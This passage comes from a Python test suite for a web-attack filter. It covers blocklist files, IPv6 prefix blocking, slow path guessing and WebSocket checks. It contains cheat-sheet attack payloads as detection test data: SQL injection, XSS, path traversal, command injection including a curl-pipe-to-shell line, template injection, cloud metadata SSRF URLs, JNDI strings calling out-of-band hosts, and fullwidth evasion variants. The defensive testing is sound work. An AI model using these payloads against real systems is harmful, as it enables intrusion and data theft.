        s, c = shield(blocklist_export_path=self.path)
        s.check("203.0.113.3", "GET", "/", headers=SCANNER)
        c.t += 1800
        s.check("203.0.113.4", "GET", "/", headers=SCANNER)
        self.assertEqual(self.read(), "deny 203.0.113.3;\ndeny 203.0.113.4;\n")
        c.t += 1801                               # the first block is over; any request notices
        s.check("198.51.100.5", "GET", "/", headers=BROWSER)
        self.assertEqual(self.read(), "deny 203.0.113.4;\n")
        c.t += 1800
        s.check("198.51.100.5", "GET", "/", headers=BROWSER)
        self.assertEqual(self.read(), "")

    def test_another_workers_expired_block_leaves_the_file_too(self):
        a, ca = shield(blocklist_export_path=self.path)
        b, cb = shield(blocklist_export_path=self.path)
        a.check("203.0.113.5", "GET", "/", headers=SCANNER)
        ca.t += 4000
        cb.t += 4000                              # worker A has gone quiet; B serves the next request
        b.check("198.51.100.6", "GET", "/", headers=BROWSER)
        b.check("203.0.113.6", "GET", "/", headers=SCANNER)
        self.assertEqual(self.read(), "deny 203.0.113.6;\n")

    def test_unblock_leaves_the_file(self):
        s, _ = shield(blocklist_export_path=self.path)
        s.check("203.0.113.7", "GET", "/", headers=SCANNER)
        s.check("203.0.113.8", "GET", "/", headers=SCANNER)
        self.assertTrue(s.unblock("203.0.113.7"))
        self.assertEqual(self.read(), "deny 203.0.113.8;\n")

    def test_only_networks_are_written(self):
        with open(self.path + ".state", "w") as f:                # whatever was left behind
            f.write('{"invalid": 9999999999, "deny all": 9999999999, "203.0.113.9": "soon", "198.51.100.0/24": 9999999999}')
        s, _ = shield(blocklist_export_path=self.path)
        s.check("not-an-address", "GET", "/", headers=SCANNER)
        s.check("203.0.113.10", "GET", "/", headers=SCANNER)
        self.assertEqual(self.read(), "deny 198.51.100.0/24;\ndeny 203.0.113.10;\n")
        with open(self.path + ".state", "w") as f:
            f.write("not json at all")
        s.check("203.0.113.11", "GET", "/", headers=SCANNER)
        self.assertEqual(self.read(), "deny 203.0.113.10;\ndeny 203.0.113.11;\n")

    def test_plain_format_and_return_value(self):
        s, _ = shield()
        s.check("203.0.113.12", "GET", "/", headers=SCANNER)
        self.assertEqual(s.export_blocklist(self.path, "plain"), 1)
        self.assertEqual(self.read(), "203.0.113.12\n")

    @unittest.skipUnless(os.name == "posix", "symbolic links")
    def test_a_link_planted_at_a_temporary_name_is_not_written_through(self):
        # Someone who can write to the directory plants a link where the next
        # temporary file will go. Its name is random; here it is made known.
        from artex_shield import util
        victim = os.path.join(self.dir.name, "victim.conf")
        with open(victim, "w") as f:
            f.write("important\n")
        s, _ = shield()
        s.check("203.0.113.70", "GET", "/", headers=SCANNER)
        with mock.patch.object(util, "secrets", mock.Mock(token_hex=lambda n: "known")):
            for name in (f"{self.path}.state.{os.getpid()}.known.tmp", f"{self.path}.{os.getpid()}.known.tmp"):
                os.symlink(victim, name)
            with self.assertRaises(OSError):
                s.export_blocklist(self.path)
        with open(victim) as f:
            self.assertEqual(f.read(), "important\n")

    @unittest.skipUnless(os.name == "posix" and hasattr(os, "O_NOFOLLOW"), "symbolic links and O_NOFOLLOW")
    def test_a_link_planted_at_the_lock_is_not_followed(self):
        elsewhere = os.path.join(self.dir.name, "created-elsewhere")
        os.symlink(elsewhere, self.path + ".lock")
        s, _ = shield(blocklist_export_path=self.path)
        self.assertEqual(s.check("203.0.113.71", "GET", "/", headers=SCANNER).action, "block")   # still decides
        self.assertFalse(os.path.exists(elsewhere))
        self.assertFalse(os.path.exists(self.path))         # nothing written without the lock

    def test_the_block_file_gets_the_usual_permissions(self):
        mask = os.umask(0o022)                              # read the umask, then put it back
        os.umask(mask)
        s, _ = shield(blocklist_export_path=self.path)
        s.check("203.0.113.72", "GET", "/", headers=SCANNER)
        for path in (self.path, self.path + ".state"):
            self.assertEqual(os.stat(path).st_mode & 0o777, 0o666 & ~mask, path)    # nginx can read it

    def test_expiry_reaches_the_file_without_another_request(self):
        s = Shield(Config(mode="enforce", blocklist_export_path=self.path, block_ttl=0.4))    # real clock
        s.check("203.0.113.13", "GET", "/", headers=SCANNER)
        self.assertEqual(self.read(), "deny 203.0.113.13;\n")
        deadline = time.time() + 5
        while self.read() and time.time() < deadline:
            time.sleep(0.05)
        self.assertEqual(self.read(), "")


class BlockTable(unittest.TestCase):
    """Issue 11: blocks are bounded, and changing IPv6 network is not a fresh start."""

    def test_block_table_is_capped(self):
        s, _ = shield(max_blocks=500, max_tracks=100)
        for i in range(5000):
            s.check(f"100.{64 + (i >> 16)}.{(i >> 8) & 255}.{i & 255}", "GET", "/", headers=SCANNER)
        self.assertLessEqual(len(s._blocks), 500)
        self.assertLessEqual(len(s.blocklist()), 500)
        self.assertEqual(s.check("100.64.19.135", "GET", "/", headers=BROWSER).action, "block")    # the latest stays
        with self.assertRaises(ValueError):
            Config(max_blocks=0)

    def test_expired_blocks_are_dropped_without_being_asked_for(self):
        s, c = shield()
        for i in range(300):
            s.check(f"100.64.{1 + i // 250}.{i % 250}", "GET", "/", headers=SCANNER)
        self.assertEqual(len(s._blocks), 300)
        c.t += 3 * 3600                           # nobody calls blocklist(); those addresses never return
        s.check("100.64.9.9", "GET", "/", headers=SCANNER)
        self.assertEqual(len(s._blocks), 1)

    def test_rotating_ipv6_networks_gets_the_wider_prefix_blocked(self):
        s, c = shield(v6_escalate_after=8)
        for i in range(7):
            s.check(f"2001:db8:5:{i:x}::1", "GET", "/", headers=SCANNER)
        self.assertEqual(s.check("2001:db8:5:99::7", "GET", "/", headers=BROWSER).action, "pass")   # seven: not yet
        s.check("2001:db8:5:7::1", "GET", "/", headers=SCANNER)                                    # the eighth
        self.assertEqual(list(s.blocklist()), ["2001:db8:5::/56"])          # one entry stands for all of them
        for fresh in ["2001:db8:5:98::7", "2001:db8:5:ff::1", "2001:db8:5:3::2"]:
            self.assertEqual(s.check(fresh, "GET", "/", headers=BROWSER).action, "block", fresh)
        self.assertEqual(s.check("2001:db8:5:100::7", "GET", "/", headers=BROWSER).action, "pass")  # the next /56
        self.assertEqual(s.check("192.0.2.5", "GET", "/", headers=BROWSER).action, "pass")
        c.t += 3601
        self.assertEqual(s.check("2001:db8:5:98::7", "GET", "/", headers=BROWSER).action, "pass")
        self.assertEqual(s.blocklist(), {})

    def test_rotation_across_wider_networks_escalates_again(self):
        s, _ = shield(v6_escalate_after=8)
        for net in range(8):                      # eight /56s, eight /64s in each
            for i in range(8):
                s.check(f"2001:db8:6:{net:x}{i:02x}::1", "GET", "/", headers=SCANNER)
        self.assertEqual(list(s.blocklist()), ["2001:db8:6::/48"])
        self.assertEqual(s.check("2001:db8:6:f00d::1", "GET", "/", headers=BROWSER).action, "block")
        self.assertEqual(s.check("2001:db8:7::1", "GET", "/", headers=BROWSER).action, "pass")
        self.assertTrue(s.unblock("2001:db8:6:f00d::1"))                 # lifting it for one address lifts the prefix
        self.assertEqual(s.check("2001:db8:6:f00d::1", "GET", "/", headers=BROWSER).action, "pass")

    def test_widening_is_off_by_default(self):
        # A /56 or /48 can hold hundreds of a provider's customers, so blocking
        # one is something an operator must ask for.
        self.assertEqual(Config().v6_escalate_after, 0)
        for s, _ in (shield(), shield(v6_escalate_after=0)):
            for i in range(40):
                s.check(f"2001:db8:5:{i:x}::1", "GET", "/", headers=SCANNER)
            self.assertEqual(len(s.blocklist()), 40)
            self.assertTrue(all(net.endswith("/64") for net in s.blocklist()))
            self.assertEqual(s.check("2001:db8:5:99::7", "GET", "/", headers=BROWSER).action, "pass")
        with self.assertRaises(ValueError):
            Config(v6_escalate_after=1)

    def test_neighbours_of_a_few_blocked_networks_are_untouched(self):
        s, c = shield(v6_escalate_after=8)
        for i in range(3):
            s.check(f"2001:db8:8:{i:x}::1", "GET", "/", headers=SCANNER)
        for i in range(16, 200):                  # the rest of the street
            c.t += 1
            self.assertEqual(s.check(f"2001:db8:8:{i:x}::1", "GET", "/", headers=BROWSER).action, "pass")


class History(unittest.TestCase):
    """Issue 16: a flood limit above 512 used to be silently ignored."""

    def test_large_rate_limit_still_fires(self):
        s, c = shield(rate_limit=600)
        hits = []
        for _ in range(5000):
            c.t += 0.01
            hits += s.check("192.0.2.240", "GET", "/", headers=BROWSER).hits
        self.assertIn("behavior:request-flood", hits)

    def test_limits_must_be_positive(self):
        for bad in [{"rate_limit": 0}, {"cadence_samples": 1}, {"half_life": 0}, {"enum_404_threshold": 0}]:
            with self.assertRaises(ValueError, msg=bad):
                Config(**bad)


class Delivery(unittest.TestCase):
    """Issue 17: logging, the callback and the file write must not hold up other requests."""

    def test_nothing_is_delivered_while_the_lock_is_held(self):
        free = []

        def probe(where):
            def try_lock():
                got = s._lock.acquire(blocking=False)
                if got:
                    s._lock.release()
                free.append((where, got))
            other = threading.Thread(target=try_lock)
            other.start()
            other.join()

        class Handler(logging.Handler):
            def emit(self, record):
                probe("log")

        log = logging.getLogger("artex_shield.delivery")
        log.propagate = False
        handler = Handler()
        log.addHandler(handler)
        self.addCleanup(log.removeHandler, handler)
        real_replace = os.replace

        def replace(src, dst):
            probe("export")
            return real_replace(src, dst)

        with tempfile.TemporaryDirectory() as d:
            s, c = shield(logger="artex_shield.delivery", on_event=lambda e: probe("callback:" + e["action"]),
                          blocklist_export_path=os.path.join(d, "deny.conf"))
            with mock.patch("artex_shield.util.os.replace", replace):     # where the export writes
                s.check("192.0.2.241", "GET", "/.env", headers=BROWSER)              # throttle
                s.check("203.0.113.100", "GET", "/", headers=SCANNER)               # block, and an export
                s.check("192.0.2.242", "GET", "/", headers=BROWSER)
                s.observe("192.0.2.242", "/swagger.json", 404)                      # score, from observe()
                s.unblock("203.0.113.100")                                           # another export
        seen = {where for where, _ in free}
        self.assertTrue({"log", "export", "callback:throttle", "callback:block", "callback:score"} <= seen, seen)
        self.assertEqual([where for where, got in free if not got], [])

    def test_callback_can_use_the_shield(self):
        seen = []
        s, _ = shield(on_event=lambda e: seen.append((e["action"], sorted(s.blocklist()), s.unblock(e["ip"]))))
        s.check("203.0.113.101", "GET", "/", headers=SCANNER)
        self.assertEqual(seen, [("block", ["203.0.113.101"], True)])
        self.assertEqual(s.check("203.0.113.101", "GET", "/", headers=BROWSER).action, "pass")


class Evasions(unittest.TestCase):
    """Issue 9: the usual ways round a payload pattern."""

    def hits(self, query, headers=BROWSER, path="/item"):
        s, _ = shield()
        return s.check("203.0.113.110", "GET", path, query, headers).hits

    def test_evasions_are_scored(self):
        cases = {
            "payload:sqli": ["id=1/**/UNION/**/SELECT/**/null--", "id=1/*x*/UNION/*y*/ALL/**/SELECT+1",
                             "id=1+/*!50000UNION*/+/*!50000SELECT*/+1", "id=1%27or%271%27=%271", "id=1%22or%221%22=%221",
                             "id=1+OR+1=1", "id=1+and+1=2--", "id=1%27+OR+%27a%27=%27a"],
            "payload:cmdi": ["host=x%0Auname+-a", "host=x%0D%0Awhoami", "host=$(sleep+5)", "host=%60sleep+5%60",
                             "host=x;sleep+5", "host=x|ls+-la", "host=x%26ping+-c+1+198.51.100.1", "host=%60ls+-la%60",
                             "host=x%0acat+/tmp/k", "host=$(ls)", "host=x%7C%7Csleep+9"],
            "payload:xss": ["q=<details+open+ontoggle=alert(1)>", "q=%22+onpointerenter=alert(1)+x=%22",
                            "q=<svg/onanimationstart=alert(1)>", "q=<body+onpageshow=alert(1)>", "q=<x+onclick=alert(1)>"],
            "payload:ssti": ["name={{config}}", "name={{7*'7'}}", "name={{+request.application.__globals__+}}",
                             "name=${T(java.lang.Runtime).getRuntime()}", "name=%23{7*7}", "name={{self}}",
                             "name={{config.items()}}", "name={{self.__init__.__globals__}}", "name={{request|attr('x')}}"],
        }
        for label, queries in cases.items():
            for q in queries:
                self.assertIn(label, self.hits(q), q)

    def test_a_comment_opened_in_one_parameter_hides_nothing_of_another(self):
        union = "id=1+union/**/select/**/null,null"
        for q in ("a=/*&" + union, "/*=1&" + union, "a=/*&b=/*!&" + union, "a=/*&" + union + "&z=*/",
                  "a=x*/&" + union + "&z=/*", "a=%2F%2A&" + union, "a=/*&id=1/*x/*y*/union/*z*/select+1,2"):
            self.assertIn("payload:sqli", self.hits(q), q)
        self.assertIn("payload:sqli", self.hits(union, path="/item/*"))
        self.assertIn("payload:xss", self.hits("q=/*%3Cscript%3Ealert(1)%3C/script%3E"))     # no comment to a browser
        # nor does a payload hide by running from one parameter into the next, for an app that joins them
        for q in ("id=1+union/*&id=*/select+null,null", "a=1+union/*&b=*/select+null,null"):
            self.assertIn("payload:sqli", self.hits(q), q)
        for q in ("from=/*&glob=/usr/**/lib/**&to=*/", "a=/*&q=union/**/members&b=select+*/", "a=union/*&b=select+a+seat",
                  "css=a{/*+union+*/}&note=/*&q=select+a+colour"):
            self.assertEqual(self.hits(q, path="/search"), [], q)

    def test_a_payload_in_fullwidth_characters(self):
        """The variants skills/homoglyph/scripts/homoglyph.py writes with its
        fullwidth policy: every character changed, or one of them. An app that
        brings text to one form reads them as the payload."""
        wide = lambda text: "".join(chr(ord(c) + 0xFEE0) if "!" <= c <= "~" else c for c in text)
        q = lambda text: "q=" + urllib.parse.quote(text)
        for label, payload in (("sqli", "1 union select null,null"), ("sqli", "1' or '1'='1"),
                               ("sqli", "1/**/union/**/select/**/1,2"), ("sqli", "1 and sleep(5)"),
                               ("xss", "<script>alert(1)</script>"), ("xss", "<img src=x onerror=alert(1)>"),
                               ("traversal", "../../../etc/passwd"), ("cmdi", "x; cat /etc/hosts"), ("cmdi", "$(id)"),
                               ("ssti", "{{7*7}}"), ("ssrf-metadata", "http://169.254.169.254/latest")):
            self.assertIn("payload:" + label, self.hits(q(payload)), payload)
            self.assertIn("payload:" + label, self.hits(q(wide(payload))), wide(payload))
            self.assertIn("payload:" + label, self.hits(q(wide(payload).replace(" ", "\u3000"))), payload)
        for label, payload in (("sqli", "1' or '1'='1"), ("xss", "<script>alert(1)</script>")):
            for i, c in enumerate(payload):
                if c not in " !(),:;?~":            # one of these alone is how prose is typed
                    one = payload[:i] + wide(c) + payload[i + 1:]
                    self.assertIn("payload:" + label, self.hits(q(one)), one)
        # a comment in one parameter hides nothing here either, and the characters may come double-encoded
        self.assertIn("payload:sqli", self.hits(q(wide("/*")) + "&id=" + urllib.parse.quote(wide("1 union/**/select/**/1,2"))))
        self.assertIn("payload:xss", self.hits("q=" + urllib.parse.quote(urllib.parse.quote(wide("<script>alert(1)</script>")))))
        self.assertIn("payload:traversal", self.hits("", path="/files/" + wide("../../../") + "x"))
        # and changed characters inside a payload do not hide the rest of it
        self.assertIn("payload:sqli", self.hits(q("1' or 'a\uff02'='a\uff02")))

    def test_fullwidth_punctuation_in_prose_is_not_a_payload(self):
        for text in ("\u5148\u505c\u6b62\u670d\u52a1\uff1bcurl http://localhost/health \u8fd4\u56de 502",
                     "java sleep\uff081000\uff09\u548c wait\uff08\uff09\u6709\u4ec0\u4e48\u533a\u522b\uff1f",
                     "\uff11\uff0e\u5b89\u88c5\uff1bls -la \u770b\u770b\uff08\u7b2c\uff12\u6b65\uff09",
                     "\u6771\u4eac\u90fd\u5343\u4ee3\u7530\u533a\uff11\uff0d\uff12\uff0d\uff13\u3000\uff21\uff22\uff23\u30d3\u30eb\uff15\uff26",
                     "\u4fa1\u683c\uff1d\uff11\uff10\uff10\uff10\u5186\uff08\u7a0e\u8fbc\uff09", "\uff31\uff06\uff21", "\uff33\uff31\uff2c\u5165\u9580",
                     "\u300cunion\u300d\uff1aselect \uff08\u540d\uff09", "\u5168\uff5cid\uff5c\u540d\u524d"):
            self.assertEqual(self.hits("q=" + urllib.parse.quote_plus(text), path="/search"), [], text)

    def test_callback_markers_are_found_anywhere_in_the_headers(self):
        jndi = "${jndi:ldap://c9abc.oast.fun/a}"
        for name, extra in {"cookie": {"Cookie": "sid=abc123; theme=" + jndi},
                            "after padding": {"X-Api-Version": "a" * 5000 + jndi},
                            "last of many": dict({f"X-Pad-{i}": "b" * 3000 for i in range(20)}, **{"X-Trace": jndi}),
                            "nested lookup in a cookie": {"Cookie": "c=${${::-j}ndi:rmi://198.51.100.1/x}"}}.items():
            self.assertIn("payload:jndi", self.hits("", dict(BROWSER, **extra)), name)
        self.assertIn("payload:oob-callback", self.hits("", dict(BROWSER, Cookie="next=//x7.interact.sh/p")))

    def test_ordinary_text_is_still_not_a_payload(self):
        for q in ["q=cats+and+dogs", "q=rock+and+roll+1999", "q=1+or+2+bedrooms", "filter=price%3D10+or+price%3D20",
                  "next=%2Flist%3Fonline%3D1%26onsale%3Dtrue", "onclick=track&onchange=1&online=1", "q=only+one=1",
                  "email=%7B%7Bemail%7D%7D&name=%7B%7B+first_name+%7D%7D", "notes=line+one%0Aline+two%0Aidea+three",
                  "q=sleep+well+tonight", "q=ping+pong+tables", "path=/usr/local/*.txt&glob=/*/*", "q=a/*b", "c=/*",
                  "tpl=${name}+${count}", "q=configuration+self+request", "comment=great+product+%231+choice",
                  "title=War+and+Peace&price=10", "q=ls&sort=id", "tags=shell|bash|ls", "cols=name%0D%0Aid%0D%0Aprice",
                  "note=shopping%0Acat+food%0Als+the+folder", "q=what+does+%60ls%60+do", "q=use+onclick%3D+in+html",
                  "q=set+onchange%3Dx", "theme=%7B%7B+settings.theme+%7D%7D", "t=%7B%7B+config.site_name+%7D%7D",
                  "q=a+%3C+b+onclick%3D1", "q=it%27s+online%3D1"]:
            self.assertEqual(self.hits(q, path="/search"), [], q)
        ordinary = dict(BROWSER, Cookie="sid=4f9c2a; _ga=GA1.2.1234.5678; consent=%7B%22ads%22%3Afalse%7D; "
                                        "last=%2Fsearch%3Fq%3Dsleep%2B(8%2Bhours); cart=3|17|42; lang=en-US")
        self.assertEqual(self.hits("page=2&id=5", ordinary, "/products"), [])

    def test_headers_are_searched_for_callback_markers_only(self):
        # A single-page app puts whatever the person typed into the address bar
        # without asking the server, and every later request repeats it as the
        # Referer. Text that would score once in a URL must not score there on
        # every request, so headers are not searched for ordinary payloads.
        typed = dict(BROWSER, Referer="https://shop.example/search?q=1' UNION SELECT null--", Host="shop.example",
                     Cookie="last=<script>alert(1)</script>")
        self.assertEqual(self.hits("", typed), [])


# What people type into a search box. Every one of these used to score as an
# attack payload: a book with a colon or a year in brackets, quoted titles
# joined by "and", recipes with apostrophes, programming questions.
EVERYDAY_SEARCHES = [
    # A developer forum's questions, which quote what attacks contain.
    "169.254.169.254 metadata timeout", "permission denied /etc/passwd", "enable xp_cmdshell sql server 2019",
    "where is win.ini on windows 11", "what is /proc/self/environ", "what is $IFS in bash", "jinja {{ user.name }} loop",
    # books
    "javascript: the good parts", "JavaScript: The Definitive Guide (7th edition)",
    "javascript: understanding the weird parts (course)", "Why We Sleep (2017) Matthew Walker",
    "'Salem's Lot", "'Dune' and '1984'", "'The Road' or 'Blood Meridian'", '"Catch-22" and "Slaughterhouse-Five"',
    "Harry Potter and the Philosopher's Stone", "The Hitchhiker's Guide to the Galaxy", "'Tis: A Memoir",
    "Charlotte's Web or Stuart Little", '"Pride and Prejudice" or "Emma"', "Don't Make Me Think (2nd edition)",
    "O'Reilly 'Learning Python' or 'Fluent Python'", "Tolkien 'The Hobbit' and 3 other books",
    "'Night Shift' or 'Skeleton Crew' stephen king", "Rock 'n' Roll: A Social History",
    "'Dune' or true crime", "'It' and 'Carrie' (1976 film)",
    # recipes
    "chicken tikka masala (serves 4)", "mac 'n' cheese", "grandma's apple pie", "salt & pepper squid",
    "bake at 350°F (175°C) for 25-30 min", "1/2 cup sugar; 2 eggs; 1 tsp vanilla", "slow cooker chili | easy | 8 hours",
    "shepherd's pie or cottage pie", "meal plan for 3 kids' and 2 adults", "fish 'n' chips", "s'mores without a campfire",
    "'no knead' bread or focaccia", "eggs benedict & hollandaise (blender)", "sourdough starter (day 1)",
    "'salt' and 'pepper' to taste", "brownies 9x13 (serves 12-16)", "2 eggs or 1 banana as substitute",
    # everyday
    "sleep (8 hours)", "how much sleep (7-9 hours) do adults need", "benchmark (2024) gpu",
    "student union select committee", "credit union select checking account",
    # programming questions
    "how to use <script tags in html", "<script async vs defer", "what does the <script> tag do",
    "python time.sleep(5) not working", "how to sleep 5 seconds in bash", "sql union select example",
    "sql union all select vs union", "mysql information_schema.tables size", "waitfor delay sql server example",
    "window.onload = function vs DOMContentLoaded", "img onerror= fallback image", "<iframe> embed youtube responsive",
    '<svg viewBox="0 0 24 24"> icon size', "jest cannot find module '../../utils'", "import styles from '../../theme.css'",
    "difference between == and === in javascript", "rust Option<T> unwrap vs expect", "c++ std::vector<int> push_back",
    "regex lookahead (?=...) example", "bash if [ -f file ]; then echo exists", "git log --oneline && git status",
    'href="javascript:void(0)" meaning', "jinja2 {{ variable|default('none') }}", "flask {{ config.SECRET_KEY }} in template",
    "find . -name '*.py' | xargs grep TODO", "python f'{name!r}' formatting", "sql where 1=1 meaning",
    "kubectl get pods -o wide | grep Running", "node fetch('/api').then(res => res.json())", "css :not(.active) selector",
    "powershell Get-ChildItem | Select-Object Name", "typescript Record<string, number>", "cron */5 * * * * every 5 minutes",
    "geekbench cpu benchmark(single core)", "<button onclick= not working", "sleep sort algorithm (joke)",
]

# Payloads from scanners and the usual cheat sheets. They must all still be
# caught, including the forms the search-text fix had to tell apart.
ATTACK_PAYLOADS = {
    "payload:sqli": [
        "1' OR '1'='1", "' OR '1'='1' --", "' OR 1=1--", '" OR "1"="1', "' OR 'a'='a", "') OR ('1'='1",
        "admin' OR 1=1#", "1 OR 1=1", "1' AND 1=1--", "1' AND 1=2--", "1 AND 1=2", "' OR ''='", "x' or 1 or 'x",
        "' or '1", "' or true--", "' or 1--", "' or 2>1--", "' and substring(@@version,1,1)='5", "' or exists(select 1)--",
        "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL,NULL--", "1 UNION ALL SELECT 1,2,3", "-1 union select 1",
        "-1 UNION SELECT username,password FROM users--", "' UNION SELECT @@version--",
        "1' UNION SELECT table_name FROM information_schema.tables--", "1 UNION/**/SELECT/**/1,2",
        "1/**/UNION/**/ALL/**/SELECT/**/NULL", "1 AND SLEEP(5)", "1' AND SLEEP(5)--", "'||pg_sleep(5)--",
        "1; SELECT pg_sleep(5)--", "1); WAITFOR DELAY '0:0:5'--", "1 AND BENCHMARK(5000000,MD5(1))",
        "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", "IF(1=1,SLEEP(5),0)", "sleep(5)",
        "1 AND extractvalue(1,concat(0x7e,version()))", "1 AND updatexml(1,concat(0x7e,user()),1)",
        "'; EXEC xp_cmdshell('whoami')--", "' AND 1=CONVERT(int,(SELECT @@version))--", "%' AND 1=1 AND '%'='",
        "1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)",
    ],
    "payload:xss": [
        "<script>alert(1)</script>", '"><script>alert(1)</script>', "<script>alert(document.domain)</script>",
        "<ScRiPt>alert(1)</sCrIpT>", "<script src=//xss.example/x.js></script>", "<script/src=data:,alert(1)>",
        "</script><script>alert(1)</script>", "<scr<script>ipt>alert(1)</scr</script>ipt>", "<svg><script>alert(1)</script>",
        "<img src=x onerror=alert(1)>", '"><img src=x onerror=alert(1)>', "<svg onload=alert(1)>", "<svg/onload=alert(1)>",
        "<body onload=alert(1)>", '<iframe src="javascript:alert(1)">', '<iframe srcdoc="&lt;script&gt;alert(1)">',
        "<iframe src=//evil.example>", "javascript:alert(1)", "javascript:alert(document.cookie)", "JaVaScRiPt:alert(1)",
        "javascript://%0aalert(1)", "javascript:%0aalert(1)", "javascript:void(0);alert(1)", '<a href="javascript:alert(1)">x</a>',
        '" onmouseover="alert(1)', "' onfocus='alert(1)' autofocus='", '" autofocus onfocus=alert(1) x="',
        "<details open ontoggle=alert(1)>", "<input autofocus onfocus=alert(1)>",
        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>", "<marquee onstart=alert(1)>", "<img src=x onerror=alert`1`>",
        "<video><source onerror=alert(1)>", '<object data="javascript:alert(1)">', "x onerror=alert(1)",
        "<img src=x onerror=alert;throw 1>", "<form action=javascript:alert(1)><input type=submit>",
    ],
    "payload:traversal": [
        "../../../etc/passwd", "../../../../../../etc/passwd", "....//....//....//etc/passwd", "..\\..\\..\\windows\\win.ini",
        "../../../../windows/win.ini", "/etc/passwd", "../../../../proc/self/environ", "../../WEB-INF/web.xml", "../../.env",
        "../../../../../../boot.ini", "../../config.php", "../../../app/etc/env.php", "..%2f..%2f..%2fetc%2fpasswd",
    ],
    "payload:cmdi": [
        "; cat /etc/passwd", "| whoami", "|| id", "&& whoami", "$(whoami)", "`id`", "; sleep 5", "| ping -c 5 127.0.0.1",
        "\ncat /etc/passwd", "; curl http://x.example/s.sh | sh", "127.0.0.1; ls -la",
    ],
    "payload:ssti": ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "{{config}}", "{{self.__init__.__globals__}}", "{{7*'7'}}"],
    "payload:ssrf-metadata": ["http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/computeMetadata/v1/"],
    "payload:jndi": ["${jndi:ldap://x.oast.fun/a}"],
}


class SearchText(unittest.TestCase):
    """Search boxes take free text. A title, a recipe or a programming question
    must not read as an attack; the attack itself still must."""

    def payload_hits(self, query, path="/search"):
        s, _ = shield()
        return [h for h in s.check("192.0.2.140", "GET", path, query, BROWSER).hits if h.startswith("payload:")]

    def test_everyday_searches_are_not_payloads(self):
        scored = {text: hits for text in EVERYDAY_SEARCHES
                  if (hits := self.payload_hits("q=" + urllib.parse.quote_plus(text)))}
        self.assertEqual(scored, {})

    def test_everyday_searches_are_served(self):
        s, c = shield()
        visit = wsgi_site(s, real=("/search",))
        for text in EVERYDAY_SEARCHES * 3:        # one person searching for all of it, three times over
            c.t += 4
            self.assertEqual(visit("/search", "q=" + urllib.parse.quote_plus(text)), 200, text)
        self.assertEqual(s._tracks["192.0.2.200"].hard, 0)

    def test_attack_payloads_are_still_caught(self):
        missed = {}
        for label, payloads in ATTACK_PAYLOADS.items():
            for payload in payloads:
                for query in ("id=" + urllib.parse.quote(payload, safe=""), "q=" + urllib.parse.quote_plus(payload)):
                    if label not in self.payload_hits(query, "/item"):
                        missed.setdefault(label, []).append(query)
        self.assertEqual(missed, {})


class SlowGuessing(unittest.TestCase):
    """Issue 10: staying under the per-minute limit used to be free for ever."""

    def test_slow_path_guessing_runs_out_of_budget(self):
        s, c = shield()
        visit = wsgi_site(s)
        answers = []
        for i in range(12 * 60 * 3):              # twelve guesses a minute, for three hours
            c.t += 5
            answers.append(visit(f"/guess-{i}"))
        self.assertEqual(answers[:60], [404] * 60)                # inside the hourly allowance
        self.assertEqual(answers[-1], 403)
        self.assertLess(answers.count(404), 200)                  # was all 2,160
        self.assertIn("192.0.2.200", s.blocklist())

    def test_a_patient_guesser_is_held_to_the_allowance(self):
        s, c = shield()
        visit = wsgi_site(s)
        found = 0
        for i in range(14 * 60 * 24):             # the old free rate, kept up for a day
            c.t += 60 / 14
            found += visit(f"/guess-{i}") == 404
        self.assertLess(found, 24 * 80)           # was 20,160; now about the allowance, 60 an hour

    def test_dead_links_inside_the_allowance_cost_nothing(self):
        s, c = shield()
        visit = wsgi_site(s)
        for hour in range(6):                     # fifty different dead links an hour, all day
            for i in range(50):
                c.t += 72
                self.assertEqual(visit(f"/old/page-{hour}-{i}"), 404)
        self.assertEqual(s._tracks["192.0.2.200"].hard, 0)
        s2, c2 = shield(slow_enum_budget=0)       # and the allowance can be switched off
        visit2 = wsgi_site(s2)
        for i in range(300):
            c2.t += 5
            self.assertEqual(visit2(f"/guess-{i}"), 404)

    def test_recon_names_are_recognised_below_the_root(self):
        for path in ["/api/swagger.json", "/api/v1/openapi.json", "/api/graphql", "/app/actuator/env",
                     "/backend/v2/api-docs", "/blog/wp-login.php", "/tools/phpmyadmin/index.php", "/x/y/swagger-ui/",
                     "/swagger.json", "/admin/users", "/console", "/metrics", "/debug/vars"]:
            s, _ = shield()
            wsgi_site(s)(path)
            self.assertEqual(s._tracks["192.0.2.200"].hard, 25, path)

    def test_plain_words_are_recon_only_at_the_root(self):
        s, c = shield()
        visit = wsgi_site(s)
        for path in ["/shop/console", "/games/console/ps5", "/blog/admin-tips", "/docs/metrics", "/team/admin",
                     "/api/metrics-report", "/guides/debug", "/swaggering", "/my-api-docs-notes", "/graphqlx"]:
            c.t += 30
            self.assertEqual(visit(path), 404)
        self.assertEqual(s._tracks["192.0.2.200"].hard, 0)


class WebSockets(unittest.TestCase):
    """Issue 12: a WebSocket handshake is a request like any other."""

    def connect(self, s, ip, path="/ws", query=b"", ua=CHROME, extra=()):
        reached, sent = [], []

        async def app(scope, receive, send):
            reached.append(scope["type"])
            await send({"type": "websocket.accept"})

        async def receive():
            return {"type": "websocket.connect"}

        async def send(message):
            sent.append(message)

        scope = {"type": "websocket", "path": path, "query_string": query, "client": (ip, 5555),
                 "headers": [(b"host", b"shop.example"), (b"user-agent", ua.encode()), (b"accept-language", b"en"),
                             (b"upgrade", b"websocket")] + list(extra)}
        asyncio.run(ShieldASGI(app, s)(scope, receive, send))
        return reached, [m["type"] for m in sent], sent

    def test_blocked_address_cannot_open_a_websocket(self):
        s, _ = shield()
        s.check("203.0.113.120", "GET", "/", headers=SCANNER)
        reached, types, sent = self.connect(s, "203.0.113.120")
        self.assertEqual((reached, types), ([], ["websocket.close"]))
        self.assertEqual(sent[0]["code"], 1008)

    def test_handshake_is_scored_like_a_request(self):
        s, _ = shield()
        reached, types, _ = self.connect(s, "203.0.113.121", ua="sqlmap/1.9")
        self.assertEqual((reached, types), ([], ["websocket.close"]))
        self.assertIn("203.0.113.121", s.blocklist())
        reached, types, _ = self.connect(s, "203.0.113.122", query=b"room=1%27%20UNION%20SELECT%20null--")
        self.assertEqual((reached, types), ([], ["websocket.close"]))
        self.assertEqual(s._tracks["203.0.113.122"].hard, 50)

    def test_ordinary_websocket_goes_through(self):
        s, _ = shield()
